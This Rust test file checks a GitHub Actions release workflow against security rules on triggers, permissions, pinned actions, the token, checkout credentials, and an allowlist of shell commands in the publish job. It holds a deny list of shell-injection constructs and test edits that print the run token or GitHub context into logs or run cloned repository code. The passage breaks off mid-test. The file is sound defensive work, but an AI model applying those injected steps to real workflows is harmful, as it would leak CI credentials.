//! Milestone J3 acceptance check (MIS-0045), and J1 of MIS-0059: `.github/workflows/release.yml`,
//! the workflow that builds and publishes a release of `codebase` when the owner pushes a tag
//! (`docs/release.md`).
//!
//! It runs on a pushed tag `v*` only; the top-level permissions are `contents: read`; there are
//! two jobs: `build` (`contents: read`, the checkout keeps no credential, `cargo build --locked`
//! for `x86_64-unknown-linux-musl`) and `publish` (`contents: write`, the only job that can
//! write, which checks nothing out and uses no action but `actions/download-artifact` into
//! `dist`). The scripts of `publish` run only an allowlist of commands (`set`, `test`, `[`,
//! `ls`, `wc`, `sha256sum`, `grep`, `cut`, `printf`, `echo`, `gh release create`), under `bash`,
//! with no command substitution or redirection; its job and steps have only the keys of an
//! allowlist, and set no environment but `GH_TOKEN` and `TAG` (MIS-0059, NB-0111 N1). The
//! token of the run appears once, as `GH_TOKEN` of the publish step, and no secret anywhere;
//! every action is pinned by a 40-hex commit; every job is bounded by a timeout; the asset is
//! the one the install step of the layer `base` downloads (`codebase-x86_64-unknown-linux-musl`
//! and its `.sha256`).
//!
//! No YAML dependency: the file must be in a small block-style subset (unquoted keys, no flow
//! collection, anchor, alias, tag, merge key, folded scalar or tab), which the reader below
//! turns into `path = value` leaves (a literal block scalar, `|` with or without its indicators,
//! is read by YAML's indentation rule); anything outside that subset is a problem. Each rule is
//! shown failing on an edited copy of the committed file.

use std::fs;
use std::path::Path;

const ASSET: &str = "codebase-x86_64-unknown-linux-musl";

fn repo_file(path: &str) -> String {
    fs::read_to_string(Path::new(env!("CARGO_MANIFEST_DIR")).join("..").join(path))
        .unwrap_or_default()
}

fn committed() -> String {
    repo_file(".github/workflows/release.yml")
}

/// One leaf of the workflow: its path (`jobs.build.steps.0.uses`) and its value. A block
/// scalar (`run: |`) is one leaf whose value is its lines; a key that opens a block is a leaf
/// whose value is empty.
#[derive(Debug)]
struct Leaf {
    path: String,
    value: String,
}

fn key_char(c: char) -> bool {
    c.is_ascii_alphanumeric() || c == '_' || c == '-'
}

fn spaces(line: &str) -> usize {
    line.len() - line.trim_start_matches(' ').len()
}

/// The problems of a scalar value outside a block scalar.
fn value_problems(value: &str) -> Vec<String> {
    let mut out = Vec::new();
    if value.starts_with(['{', '[', '&', '*', '!', '>', '%', '@', '`']) {
        out.push(format!("a value outside the subset: {value}"));
    }
    if let Some(inside) = value.strip_prefix('"') {
        match inside.strip_suffix('"') {
            Some(text) if !text.contains('"') && !text.contains('\\') => {}
            _ => out.push(format!("a double-quoted value that is not simple: {value}")),
        }
    } else if value.starts_with('\'') {
        out.push(format!("a single-quoted value: {value}"));
    } else if value.contains(" #") && !value.contains("@") {
        // A comment after a value is allowed only after a pinned action (`@<sha> # v4.2.2`).
        out.push(format!("a comment after a value: {value}"));
    }
    out
}

/// A literal block scalar being read: its leaf, the column of its key, and the indent of its
/// content once known (from the indentation indicator, or from its first line that is not
/// empty).
struct Scalar {
    leaf: Leaf,
    key_indent: usize,
    content: Option<usize>,
}

/// The header of a literal block scalar: `|`, then at most one chomping indicator (`-` or `+`)
/// and at most one indentation indicator (`1` to `9`), in either order. `Some` with the
/// indentation indicator, if any; `None` for any other value.
fn block_header(value: &str) -> Option<Option<usize>> {
    let rest = value.strip_prefix('|')?;
    let mut chomping = false;
    let mut indentation = None;
    for c in rest.chars() {
        match c {
            '-' | '+' if !chomping => chomping = true,
            '1'..='9' if indentation.is_none() => {
                indentation = c.to_digit(10).and_then(|d| usize::try_from(d).ok());
            }
            _ => return None,
        }
    }
    Some(indentation)
}

/// Reads the workflow into leaves, and the problems of every line outside the subset.
fn read(text: &str) -> (Vec<Leaf>, Vec<String>) {
    let mut leaves = Vec::new();
    let mut problems = Vec::new();
    if text.contains('\r') || text.contains('\t') {
        problems.push("a carriage return or a tab".to_owned());
    }
    // (indent of the key, segment), and the next index of each sequence by its path.
    let mut stack: Vec<(usize, String)> = Vec::new();
    let mut counters: std::collections::BTreeMap<String, usize> = Default::default();
    // The block scalar being read.
    let mut scalar: Option<Scalar> = None;
    for (number, line) in text.lines().enumerate() {
        let number = number + 1;
        let indent = spaces(line);
        if let Some(block) = scalar.as_mut() {
            // YAML's rule: the content is indented by the indicator from the key's column, or,
            // with no indicator, as its first line that is not empty, which is deeper than the
            // key; empty lines belong to it, and the first line less indented ends it.
            if line.trim().is_empty() {
                block.leaf.value.push('\n');
                continue;
            }
            let content = *block
                .content
                .get_or_insert(indent.max(block.key_indent + 1));
            if indent >= content {
                block.leaf.value.push_str(line.trim_start());
                block.leaf.value.push('\n');
                continue;
            }
            if indent > block.key_indent {
                problems.push(format!(
                    "line {number}: a line of a block scalar less indented than its content"
                ));
            }
            if let Some(block) = scalar.take() {
                leaves.push(block.leaf);
            }
        }
        let trimmed = line.trim();
        if trimmed.is_empty() || trimmed.starts_with('#') {
            continue;
        }
        if trimmed == "---" || trimmed == "..." {
            problems.push(format!("line {number}: a document marker"));
            continue;
        }
        let (dash, content, key_indent) = match trimmed.strip_prefix("- ") {
            Some(rest) => (true, rest.trim_start(), indent + 2),
            None => (false, trimmed, indent),
        };
        while stack.last().is_some_and(|(at, _)| *at >= indent) {
            stack.pop();
        }
        let parent: Vec<&str> = stack.iter().map(|(_, s)| s.as_str()).collect();
        let parent = parent.join(".");
        let mut base = parent.clone();
        if dash {
            if stack.is_empty() {
                problems.push(format!("line {number}: a sequence at the top"));
            }
            let counter = counters.entry(parent.clone()).or_insert(0);
            let index = counter.to_string();
            *counter += 1;
            base = if parent.is_empty() {
                index.clone()
            } else {
                format!("{parent}.{index}")
            };
            stack.push((indent, index));
        }
        let colon = content
            .find(": ")
            .or_else(|| content.ends_with(':').then(|| content.len() - 1));
        let Some(at) = colon else {
            if dash {
                problems.extend(
                    value_problems(content)
                        .into_iter()
                        .map(|p| format!("line {number}: {p}")),
                );
                leaves.push(Leaf {
                    path: base,
                    value: content.to_owned(),
                });
            } else {
                problems.push(format!("line {number}: not `key: value`: {trimmed}"));
            }
            continue;
        };
        let key = content.get(..at).unwrap_or_default();
        let value = content.get(at + 1..).unwrap_or_default().trim();
        if key.is_empty() || !key.chars().all(key_char) {
            problems.push(format!("line {number}: a key outside the subset: {key}"));
            continue;
        }
        let path = if base.is_empty() {
            key.to_owned()
        } else {
            format!("{base}.{key}")
        };
        if value.is_empty() {
            // A key that opens a block is a leaf too, with an empty value: an empty mapping
            // (`workflow_dispatch:`) is a key like any other.
            leaves.push(Leaf {
                path,
                value: String::new(),
            });
            stack.push((key_indent, key.to_owned()));
        } else if let Some(indicator) = block_header(value) {
            scalar = Some(Scalar {
                leaf: Leaf {
                    path,
                    value: String::new(),
                },
                key_indent,
                content: indicator.map(|m| key_indent + m),
            });
        } else {
            problems.extend(
                value_problems(value)
                    .into_iter()
                    .map(|p| format!("line {number}: {p}")),
            );
            leaves.push(Leaf {
                path,
                value: value.to_owned(),
            });
        }
    }
    if let Some(block) = scalar.take() {
        leaves.push(block.leaf);
    }
    (leaves, problems)
}

fn values<'a>(leaves: &'a [Leaf], path: &str) -> Vec<&'a str> {
    leaves
        .iter()
        .filter(|leaf| leaf.path == path)
        .map(|leaf| leaf.value.as_str())
        .collect()
}

/// The leaves under `prefix.` (the prefix removed).
fn under<'a>(leaves: &'a [Leaf], prefix: &str) -> Vec<(&'a str, &'a str)> {
    let prefix = format!("{prefix}.");
    leaves
        .iter()
        .filter_map(|leaf| {
            leaf.path
                .strip_prefix(&prefix)
                .map(|rest| (rest, leaf.value.as_str()))
        })
        .collect()
}

fn pinned(action: &str) -> bool {
    let action = action.split(" #").next().unwrap_or_default().trim();
    let Some((name, version)) = action.split_once('@') else {
        return false;
    };
    let parts: Vec<&str> = name.split('/').collect();
    parts.len() >= 2
        && parts
            .iter()
            .all(|p| !p.is_empty() && p.chars().all(|c| key_char(c) || c == '.'))
        && version.len() == 40
        && version
            .bytes()
            .all(|b| b.is_ascii_digit() || (b'a'..=b'f').contains(&b))
}

/// Every place, outside comments, where the text names the token or a secret: the word
/// `secrets`, `github_token`, or the `github` context other than by a property that is not
/// `token` (or as the owner of an action, `github/...`). GitHub expressions ignore case.
fn token_mentions(leaves: &[Leaf]) -> Vec<String> {
    let mut out = Vec::new();
    for leaf in leaves {
        let lower = format!("{} {}", leaf.path, leaf.value).to_lowercase();
        let mut words: Vec<(usize, &str)> = Vec::new();
        let mut start: Option<usize> = None;
        for (at, c) in lower
            .char_indices()
            .chain(std::iter::once((lower.len(), ' ')))
        {
            match (key_char(c), start) {
                (true, None) => start = Some(at),
                (false, Some(from)) => {
                    words.push((from, lower.get(from..at).unwrap_or_default()));
                    start = None;
                }
                _ => {}
            }
        }
        for (at, word) in words {
            let after = lower
                .get(at + word.len()..)
                .unwrap_or_default()
                .trim_start();
            let named = match word {
                "secrets" | "github_token" => true,
                "github" => match after.strip_prefix('.') {
                    Some(property) => {
                        let property: String = property
                            .trim_start()
                            .chars()
                            .take_while(|c| key_char(*c))
                            .collect();
                        property.is_empty() || property == "token"
                    }
                    None => !after.starts_with('/'),
                },
                _ => false,
            };
            if named {
                out.push(leaf.path.clone());
            }
        }
    }
    out
}

/// The commands a script of `publish` may run: none of them runs, reads as code, or downloads
/// another program, and `gh` only creates the release (NB-0111 N1).
const ALLOWED: [&str; 10] = [
    "set",
    "test",
    "[",
    "ls",
    "wc",
    "sha256sum",
    "grep",
    "cut",
    "printf",
    "echo",
];

/// What a script of `publish` may not hold anywhere, quoted or not: a command substitution, a
/// process substitution, a redirection to a file, a here-document, or a write to the files that
/// change the next steps (`$GITHUB_ENV`, `$GITHUB_PATH`).
const REFUSED: [&str; 12] = [
    "`",
    "$(",
    "<(",
    ">(",
    ">",
    "<<",
    "GITHUB_ENV",
    "GITHUB_PATH",
    // MIS-0063 J3 (NB-0113 N1): what `commands` cannot read. ANSI-C quoting hides a quote from
    // the scan; `@P` expands a value as a prompt, which runs the command substitutions in it.
    "$'",
    "@P",
    // NB-0117: an indirect expansion and the old arithmetic form both evaluate a name or an
    // expression where a subscript can run a command.
    "${!",
    "$[",
];

/// The one `set` a script of `publish` may run.
const COMMITTED_SET: &str = "set -euo pipefail";

/// The one `gh release create` of the committed workflow, whitespace collapsed: nothing else
/// creates a release (NB-0113 N3).
const COMMITTED_CREATE: &str = "gh release create \"$TAG\" --repo \"$GITHUB_REPOSITORY\" --verify-tag --title \"codebase $TAG\" --notes \"The Linux binary of codebase at $TAG and its SHA-256 (docs/release.md).\" \"dist/$ASSET\" \"dist/$ASSET.sha256\"";

/// The operators of `test` and `[` that evaluate their operands as arithmetic, where an array
/// subscript runs a command substitution, and the test of a variable by name (`-v`).
const TEST_REFUSED: [&str; 7] = ["-v", "-eq", "-ne", "-lt", "-le", "-gt", "-ge"];

/// The word as the shell reads it once its quotes and backslashes are gone: `"-eq"`, `'-v'` and
/// `-\eq` are the operators they spell (NB-0117).
fn unquoted(word: &str) -> String {
    word.chars()
        .filter(|c| !matches!(c, '"' | '\'' | '\\'))
        .collect()
}

/// A parameter expansion `${name:offset}` whose offset is not digits: the offset is evaluated as
/// arithmetic, where a subscript can run a command. `${x:-d}`, `${x:=d}`, `${x:+d}` and
/// `${x:?d}` are not offsets (NB-0117).
fn non_numeric_offset(script: &str) -> Option<String> {
    let mut rest = script;
    while let Some(at) = rest.find("${") {
        let after = &rest[at + 2..];
        let end = after.find('}').unwrap_or(after.len());
        let body = &after[..end];
        if let Some(colon) = body.find(':') {
            let tail = &body[colon + 1..];
            let offset = tail.split(':').next().unwrap_or("");
            let default = tail.starts_with(['-', '=', '+', '?']);
            let numeric = !offset.is_empty() && offset.chars().all(|c| c.is_ascii_digit());
            if !default && !numeric {
                return Some(format!("${{{body}}}"));
            }
        }
        rest = &after[end..];
    }
    None
}

/// The simple commands of a script, in order: the text between two separators (a new line,
/// `;`, `&`, `|`, `(`, `)`, `{`, `}`) outside quotes, without its comments.
fn commands(script: &str) -> Vec<String> {
    let joined = script.replace("\\\n", "");
    let mut out = Vec::new();
    let mut current = String::new();
    let (mut single, mut double, mut escaped, mut comment) = (false, false, false, false);
    for c in joined.chars() {
        if comment {
            if c == '\n' {
                comment = false;
                out.push(std::mem::take(&mut current));
            }
            continue;
        }
        if escaped {
            escaped = false;
            current.push(c);
            continue;
        }
        match c {
            '\\' if !single => {
                escaped = true;
                current.push(c);
            }
            '\'' if !double => {
                single = !single;
                current.push(c);
            }
            '"' if !single => {
                double = !double;
                current.push(c);
            }
            '#' if !single && !double && current.chars().last().is_none_or(char::is_whitespace) => {
                comment = true;
            }
            '\n' | ';' | '&' | '|' | '(' | ')' | '{' | '}' if !single && !double => {
                out.push(std::mem::take(&mut current));
            }
            _ => current.push(c),
        }
    }
    out.push(current);
    out.into_iter()
        .map(|command| command.trim().to_owned())
        .filter(|command| !command.is_empty())
        .collect()
}

/// Why a script of `publish` may run code that is not one of the commands of its allowlist:
/// a command outside `ALLOWED` (a path, a variable, an interpreter, a program that runs another),
/// `gh` for anything but `gh release create`, or a construct of `REFUSED`. `None` for a script
/// that runs only the allowlist.
fn foreign_code(script: &str) -> Option<String> {
    if let Some(refused) = REFUSED.iter().find(|refused| script.contains(*refused)) {
        return Some(format!("`{refused}`"));
    }
    if let Some(expansion) = non_numeric_offset(script) {
        return Some(format!("`{expansion}`, an offset that is evaluated"));
    }
    for command in commands(script) {
        let words: Vec<&str> = command.split_whitespace().collect();
        let first = words.first().copied().unwrap_or_default();
        if first == "gh" {
            if words.get(1..3) != Some(&["release", "create"][..]) {
                return Some("`gh` for something else than `gh release create`".to_owned());
            }
            if words.join(" ") != COMMITTED_CREATE {
                return Some(
                    "`gh release create` with other arguments than the committed workflow's"
                        .to_owned(),
                );
            }
        } else if !ALLOWED.contains(&first) {
            return Some(format!("`{first}`, which is not in the allowlist"));
        } else if first == "set" && words.join(" ") != COMMITTED_SET {
            return Some(format!(
                "`{}`: `set` is only `{COMMITTED_SET}`",
                words.join(" ")
            ));
        } else if first == "printf" && words.iter().skip(1).any(|w| unquoted(w).starts_with("-v")) {
            return Some("`printf -v`, which writes a variable".to_owned());
        } else if ["test", "["].contains(&first)
            && let Some(operator) = words
                .iter()
                .find(|w| TEST_REFUSED.contains(&unquoted(w).as_str()))
        {
            return Some(format!(
                "`{first} ... {operator}`, which evaluates its operands"
            ));
        }
    }
    None
}

/// The keys a job of `publish` and its steps may have, the environment a step may set, and the
/// one action it may use, with its inputs.
const PUBLISH_KEYS: [&str; 6] = [
    "name",
    "needs",
    "runs-on",
    "timeout-minutes",
    "permissions",
    "steps",
];
const STEP_KEYS: [&str; 7] = [
    "name",
    "uses",
    "with",
    "run",
    "shell",
    "env",
    "working-directory",
];
const STEP_ENV: [&str; 2] = ["GH_TOKEN", "TAG"];
const TOP_ENV: [&str; 5] = [
    "CARGO_TERM_COLOR",
    "CARGO_INCREMENTAL",
    "CARGO_NET_RETRY",
    "RUSTUP_MAX_RETRIES",
    "ASSET",
];

/// The problems of `publish` beyond its scripts: a key of the job or of a step outside its
/// allowlist (`defaults`, `container`, `env`, `services`, `if`...), a shell other than `bash`,
/// an environment a step sets other than `GH_TOKEN` and `TAG`, a top-level environment other
/// than the one of the committed file, and a download elsewhere than `dist`.
fn publish_problems(leaves: &[Leaf]) -> Vec<String> {
    let mut out = Vec::new();
    for leaf in leaves {
        let segments: Vec<&str> = leaf.path.split('.').collect();
        if let ["env", key, ..] = segments.as_slice()
            && !TOP_ENV.contains(key)
        {
            out.push(format!("a top-level env `{key}`"));
        }
        let ["jobs", "publish", rest @ ..] = segments.as_slice() else {
            continue;
        };
        let Some(key) = rest.first() else {
            continue;
        };
        if !PUBLISH_KEYS.contains(key) {
            out.push(format!("`publish` has a key `{key}`"));
            continue;
        }
        let ["steps", _, step_key, inner @ ..] = rest else {
            continue;
        };
        if !STEP_KEYS.contains(step_key) {
            out.push(format!(
                "`publish` has a step key `{step_key}`: {}",
                leaf.path
            ));
            continue;
        }
        match (*step_key, inner) {
            ("shell", []) if leaf.value != "bash" => out.push(format!(
                "`publish` runs a step with the shell `{}`, not `bash`",
                leaf.value
            )),
            ("env", [name, ..]) if !STEP_ENV.contains(name) => {
                out.push(format!("`publish` sets the environment `{name}`"));
            }
            ("working-directory", []) if leaf.value != "dist" => out.push(format!(
                "`publish` runs a step elsewhere than `dist`: {}",
                leaf.value
            )),
            ("with", [input]) => {
                let expected = match *input {
                    "name" => "release",
                    "path" => "dist",
                    _ => "",
                };
                if leaf.value != expected {
                    out.push(format!(
                        "`publish` downloads the artifact elsewhere or otherwise: {}={}",
                        leaf.path, leaf.value
                    ));
                }
            }
            ("with", [_, ..]) => out.push(format!(
                "`publish` downloads the artifact elsewhere or otherwise: {}",
                leaf.path
            )),
            _ => {}
        }
    }
    out
}

/// Every problem of the text of a release workflow.
fn problems(text: &str) -> Vec<String> {
    let (leaves, mut out) = read(text);

    // The top: these keys, and nothing else.
    let mut top: Vec<&str> = leaves
        .iter()
        .filter_map(|leaf| leaf.path.split('.').next())
        .collect();
    top.dedup();
    for key in &top {
        if !["name", "on", "permissions", "concurrency", "env", "jobs"].contains(key) {
            out.push(format!("a top-level key `{key}`"));
        }
    }

    // A pushed tag `v*`, and no other trigger.
    let on: Vec<String> = under(&leaves, "on")
        .iter()
        .map(|(path, value)| format!("{path}={value}"))
        .collect();
    if on != ["push=", "push.tags=", "push.tags.0=\"v*\""] {
        out.push(format!(
            "the triggers are not a pushed tag `v*` only: {on:?}"
        ));
    }

    // Permissions: `contents: read` at the top and for `build`, `contents: write` for
    // `publish`, nothing else anywhere.
    let permissions = |prefix: &str| -> Vec<String> {
        under(&leaves, prefix)
            .iter()
            .map(|(path, value)| format!("{path}={value}"))
            .collect()
    };
    if permissions("permissions") != ["contents=read"] {
        out.push("the top-level permissions are not `contents: read` alone".to_owned());
    }
    if values(&leaves, "permissions").iter().any(|v| !v.is_empty()) {
        out.push("the top-level permissions are a scalar".to_owned());
    }

    // Two jobs, `build` and `publish`.
    let mut jobs: Vec<&str> = under(&leaves, "jobs")
        .iter()
        .filter_map(|(path, _)| path.split('.').next())
        .collect();
    jobs.dedup();
    if jobs != ["build", "publish"] {
        out.push(format!("the jobs are not `build` then `publish`: {jobs:?}"));
    }
    if permissions("jobs.build.permissions") != ["contents=read"] {
        out.push("`build` has other permissions than `contents: read`".to_owned());
    }
    if permissions("jobs.publish.permissions") != ["contents=write"] {
        out.push("`publish` has other permissions than `contents: write`".to_owned());
    }
    if values(&leaves, "jobs.publish.needs") != ["build"] {
        out.push("`publish` does not need `build`".to_owned());
    }
    for job in ["build", "publish"] {
        let timeout = values(&leaves, &format!("jobs.{job}.timeout-minutes"));
        if timeout.len() != 1 || timeout.iter().any(|t| t.parse::<u32>().is_err()) {
            out.push(format!("`{job}` has no timeout"));
        }
    }
    // Any `permissions` key elsewhere (a step cannot have one, a job with `uses:` could).
    for leaf in &leaves {
        let path = &leaf.path;
        let allowed = [
            "permissions",
            "jobs.build.permissions",
            "jobs.publish.permissions",
        ]
        .iter()
        .any(|block| path == block || path.starts_with(&format!("{block}.")));
        if !allowed && path.split('.').any(|segment| segment == "permissions") {
            out.push(format!("a permission at {path}"));
        }
    }

    // Actions: pinned by a commit, only as the `uses` of a step.
    for leaf in &leaves {
        let segments: Vec<&str> = leaf.path.split('.').collect();
        if segments.last() == Some(&"uses") {
            let step = segments.len() == 5
                && segments.first() == Some(&"jobs")
                && segments.get(2) == Some(&"steps");
            if !step {
                out.push(format!("a `uses` that is not a step's: {}", leaf.path));
            }
            if !pinned(&leaf.value) {
                out.push(format!("an action not pinned by a commit: {}", leaf.value));
            }
        }
    }

    // The checkout: in `build` only, keeping no credential.
    for (path, value) in under(&leaves, "jobs.publish") {
        if value.contains("actions/checkout") || value.contains("cargo ") {
            out.push(format!("`publish` checks out or runs cargo: {path}"));
        }
        if path.rsplit('.').next() == Some("uses")
            && !value.starts_with("actions/download-artifact@")
        {
            out.push(format!(
                "`publish` uses an action other than `actions/download-artifact`: {path}"
            ));
        }
        if path.rsplit('.').next() == Some("run")
            && let Some(why) = foreign_code(value)
        {
            out.push(format!(
                "`publish` runs code outside its allowlist: {path} ({why})"
            ));
        }
    }
    out.extend(publish_problems(&leaves));
    let checkouts: Vec<&str> = under(&leaves, "jobs.build.steps")
        .into_iter()
        .filter(|(path, value)| path.ends_with(".uses") && value.starts_with("actions/checkout@"))
        .map(|(path, _)| path)
        .collect();
    if checkouts.len() != 1 {
        out.push("`build` does not check out once".to_owned());
    }
    for path in checkouts {
        let step = path.trim_end_matches(".uses");
        let keep = values(
            &leaves,
            &format!("jobs.build.steps.{step}.with.persist-credentials"),
        );
        if keep != ["false"] {
            out.push("the checkout keeps its credential".to_owned());
        }
    }

    // The token: once, as `GH_TOKEN` of a step of `publish`; no secret.
    let mentions = token_mentions(&leaves);
    let allowed: Vec<&String> = mentions
        .iter()
        .filter(|path| {
            let segments: Vec<&str> = path.split('.').collect();
            segments.len() == 6
                && segments.get(..3) == Some(&["jobs", "publish", "steps"][..])
                && segments.get(4..) == Some(&["env", "GH_TOKEN"][..])
        })
        .collect();
    if mentions.len() != 1 || allowed.len() != 1 {
        out.push(format!(
            "the token or a secret is named elsewhere than `GH_TOKEN` of `publish`: {mentions:?}"
        ));
    }
    for leaf in &leaves {
        if leaf.path.ends_with(".GH_TOKEN") && leaf.value != "${{ github.token }}" {
            out.push(format!(
                "GH_TOKEN is not the token of the run: {}",
                leaf.value
            ));
        }
    }

    // The build and the asset.
    let scripts: Vec<&str> = under(&leaves, "jobs.build.steps")
        .into_iter()
        .filter(|(path, _)| path.ends_with(".run"))
        .map(|(_, value)| value)
        .collect();
    let build_line =
        "cargo build --release --locked -p codebase --target x86_64-unknown-linux-musl";
    if !scripts
        .iter()
        .any(|script| script.lines().any(|line| line.trim() == build_line))
    {
        out.push(format!("`build` does not run `{build_line}`"));
    }
    if values(&leaves, "env.ASSET") != [ASSET] {
        out.push(format!("the asset is not `{ASSET}`"));
    }
    if !scripts.iter().any(|script| {
        script
            .lines()
            .any(|line| line.trim() == "sha256sum \"$ASSET\" > \"$ASSET.sha256\"")
    }) {
        out.push("`build` does not write the SHA-256 of the asset".to_owned());
    }
    let publish: String = under(&leaves, "jobs.publish.steps")
        .into_iter()
        .filter(|(path, _)| path.ends_with(".run"))
        .map(|(_, value)| value)
        .collect();
    if !publish.contains("\"dist/$ASSET\" \"dist/$ASSET.sha256\"") {
        out.push("`publish` does not publish the asset and its SHA-256".to_owned());
    }
    out
}

#[test]
fn the_committed_workflow_passes() {
    let text = committed();
    assert!(!text.is_empty(), "release.yml is missing");
    assert_eq!(problems(&text), Vec::<String>::new());
}

/// The asset of the workflow is the one the install step of the layer `base` downloads, from
/// the releases of this repository.
#[test]
fn the_asset_is_the_one_the_install_step_downloads() {
    let template = repo_file("layers/base/files/.github/workflows/check.yml.j2");
    assert!(
        template.contains(&format!("asset={ASSET}\n")),
        "the install step of base downloads another asset"
    );
    assert!(template.contains(
        "url=\"https://github.com/forgeron-sh/codebase/releases/download/$CODEBASE_VERSION\""
    ));
    assert!(template.contains("for file in \"$asset\" \"$asset.sha256\"; do"));
    let docs = repo_file("docs/release.md");
    assert!(docs.contains(ASSET), "docs/release.md names the asset");
    assert!(docs.contains(".github/workflows/release.yml"));
}

fn fails_with(text: &str, needle: &str) {
    let found = problems(text);
    assert!(
        found.iter().any(|p| p.contains(needle)),
        "expected a problem with `{needle}`: {found:?}"
    );
}

fn replaced(from: &str, to: &str) -> String {
    let text = committed();
    assert!(text.contains(from), "{from}");
    text.replacen(from, to, 1)
}

#[test]
fn another_trigger_fails() {
    for trigger in [
        "  workflow_dispatch:\n",
        "  pull_request_target:\n",
        "  pull_request:\n",
    ] {
        let text = replaced(
            "  push:\n    tags:\n",
            &format!("{trigger}  push:\n    tags:\n"),
        );
        fails_with(&text, "the triggers");
    }
    fails_with(
        &replaced("      - \"v*\"\n", "      - \"*\"\n"),
        "the triggers",
    );
    fails_with(
        &replaced("    tags:\n", "    branches:\n      - main\n    tags:\n"),
        "the triggers",
    );
}

#[test]
fn a_wider_permission_fails() {
    fails_with(
        &replaced(
            "permissions:\n  contents: read\n",
            "permissions:\n  contents: write\n",
        ),
        "top-level permissions",
    );
    fails_with(
        &replaced(
            "permissions:\n  contents: read\n",
            "permissions:\n  contents: read\n  id-token: write\n",
        ),
        "top-level permissions",
    );
    fails_with(
        &replaced(
            "    permissions:\n      contents: read\n",
            "    permissions:\n      contents: write\n",
        ),
        "`build` has other permissions",
    );
    fails_with(
        &replaced(
            "    permissions:\n      contents: write\n",
            "    permissions:\n      contents: write\n      packages: write\n",
        ),
        "`publish` has other permissions",
    );
    fails_with(
        &replaced(
            "    permissions:\n      contents: write\n",
            "    permissions: write-all\n",
        ),
        "`publish` has other permissions",
    );
}

#[test]
fn a_flow_collection_an_anchor_or_a_quoted_key_fails() {
    fails_with(
        &replaced(
            "    permissions:\n      contents: write\n",
            "    permissions: { contents: write, actions: write }\n",
        ),
        "outside the subset",
    );
    fails_with(
        &replaced(
            "permissions:\n  contents: read\n",
            "permissions: &p\n  contents: read\n",
        ),
        "outside the subset",
    );
    fails_with(
        &replaced("  publish:\n", "  \"publish\":\n"),
        "a key outside the subset",
    );
    fails_with(
        &replaced("jobs:\n", "<<: *x\njobs:\n"),
        "outside the subset",
    );
}

#[test]
fn an_action_not_pinned_by_a_commit_fails() {
    fails_with(
        &replaced(
            "actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683 # v4.2.2",
            "actions/checkout@v4.2.2",
        ),
        "not pinned",
    );
    fails_with(
        &replaced(
            "actions/download-artifact@d3f86a106a0bac45b974a628896c90dbdf5c8093",
            "actions/download-artifact@main",
        ),
        "not pinned",
    );
}

#[test]
fn the_token_or_a_secret_elsewhere_fails() {
    fails_with(
        &replaced(
            "  ASSET: codebase-x86_64-unknown-linux-musl\n",
            "  ASSET: codebase-x86_64-unknown-linux-musl\n  GH_TOKEN: ${{ github.token }}\n",
        ),
        "the token or a secret",
    );
    fails_with(
        &replaced(
            "GH_TOKEN: ${{ github.token }}",
            "GH_TOKEN: ${{ secrets.GITHUB_TOKEN }}",
        ),
        "the token or a secret",
    );
    fails_with(
        &replaced(
            "          cargo build --release",
            "          echo \"${{ toJSON(github) }}\"\n          cargo build --release",
        ),
        "the token or a secret",
    );
    fails_with(
        &replaced(
            "          cargo build --release",
            "          echo \"${{ GitHub.Token }}\"\n          cargo build --release",
        ),
        "the token or a secret",
    );
}

#[test]
fn a_checkout_that_keeps_its_credential_or_runs_in_publish_fails() {
    fails_with(
        &replaced(
            "          persist-credentials: false\n",
            "          persist-credentials: true\n",
        ),
        "keeps its credential",
    );
    fails_with(
        &replaced(
            "    steps:\n      - uses: actions/download-artifact",
            "    steps:\n      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683 # v4.2.2\n      - uses: actions/download-artifact",
        ),
        "`publish` checks out",
    );
}

#[test]
fn a_job_without_a_timeout_or_another_job_fails() {
    fails_with(
        &replaced("    timeout-minutes: 15\n", ""),
        "`publish` has no timeout",
    );
    fails_with(
        &replaced(
            "  publish:\n",
            "  extra:\n    runs-on: ubuntu-24.04\n    timeout-minutes: 5\n    steps:\n      - run: true\n  publish:\n",
        ),
        "the jobs are not",
    );
}

#[test]
fn another_build_or_asset_fails() {
    fails_with(
        &replaced(
            "cargo build --release --locked -p codebase",
            "cargo build --release -p codebase",
        ),
        "does not run",
    );
    fails_with(
        &replaced(
            "  ASSET: codebase-x86_64-unknown-linux-musl\n",
            "  ASSET: codebase-linux\n",
        ),
        "the asset is not",
    );
    fails_with(
        &replaced(
            "          sha256sum \"$ASSET\" > \"$ASSET.sha256\"\n",
            "          sha256sum \"dist/$ASSET\" > \"$ASSET.sha256\"\n",
        ),
        "SHA-256 of the asset",
    );
}

/// A block scalar with a chomping or an indentation indicator (`|-`, `|+`, `|2`) is a block
/// scalar: its lines are its content, never keys (MIS-0045 review N2). Here YAML reads
/// `persist-credentials: false` as the text of `clean`, and the checkout keeps its credential.
#[test]
fn a_key_inside_a_block_scalar_with_an_indicator_is_its_content() {
    for header in ["|-", "|+", "|2", "|2-", "|-2", "|"] {
        fails_with(
            &replaced(
                "          persist-credentials: false\n",
                &format!("          clean: {header}\n            persist-credentials: false\n"),
            ),
            "keeps its credential",
        );
    }
    // A content line less indented than the indicator says, but more than the key, is not YAML.
    fails_with(
        &replaced(
            "          persist-credentials: false\n",
            "          clean: |4\n            persist-credentials: false\n",
        ),
        "a block scalar",
    );
    // A folded scalar stays outside the subset.
    fails_with(
        &replaced(
            "          persist-credentials: false\n",
            "          clean: >-\n            x\n          persist-credentials: false\n",
        ),
        "outside the subset",
    );
}

/// The block scalar ends where YAML ends it: the key after it is still read.
#[test]
fn a_block_scalar_with_an_indicator_hides_no_following_key() {
    for header in ["|-", "|+", "|2", "|"] {
        let text = replaced(
            "          persist-credentials: false\n",
            &format!(
                "          clean: {header}\n            x\n\n            y\n          persist-credentials: false\n"
            ),
        );
        assert_eq!(problems(&text), Vec::<String>::new(), "{header}");
    }
    // An empty block scalar: the next line, at the key's column, is the next key.
    let text = replaced(
        "          persist-credentials: false\n",
        "          clean: |-\n          persist-credentials: false\n",
    );
    assert_eq!(problems(&text), Vec::<String>::new());
    // `persist-credentials: true` after a block scalar is still seen.
    fails_with(
        &replaced(
            "          persist-credentials: false\n",
            "          clean: |-\n            x\n          persist-credentials: true\n",
        ),
        "keeps its credential",
    );
}

/// `publish` runs no code of the repository: no `git`, no script of the tree, no action but
/// `actions/download-artifact`, and `gh` only to create the release (MIS-0045 review N2).
#[test]
fn publish_running_code_of_the_repository_fails() {
    let before = "      - name: Create the release\n";
    for script in [
        "git clone \"https://github.com/$GITHUB_REPOSITORY\" repo && ./repo/script",
        "./script.sh",
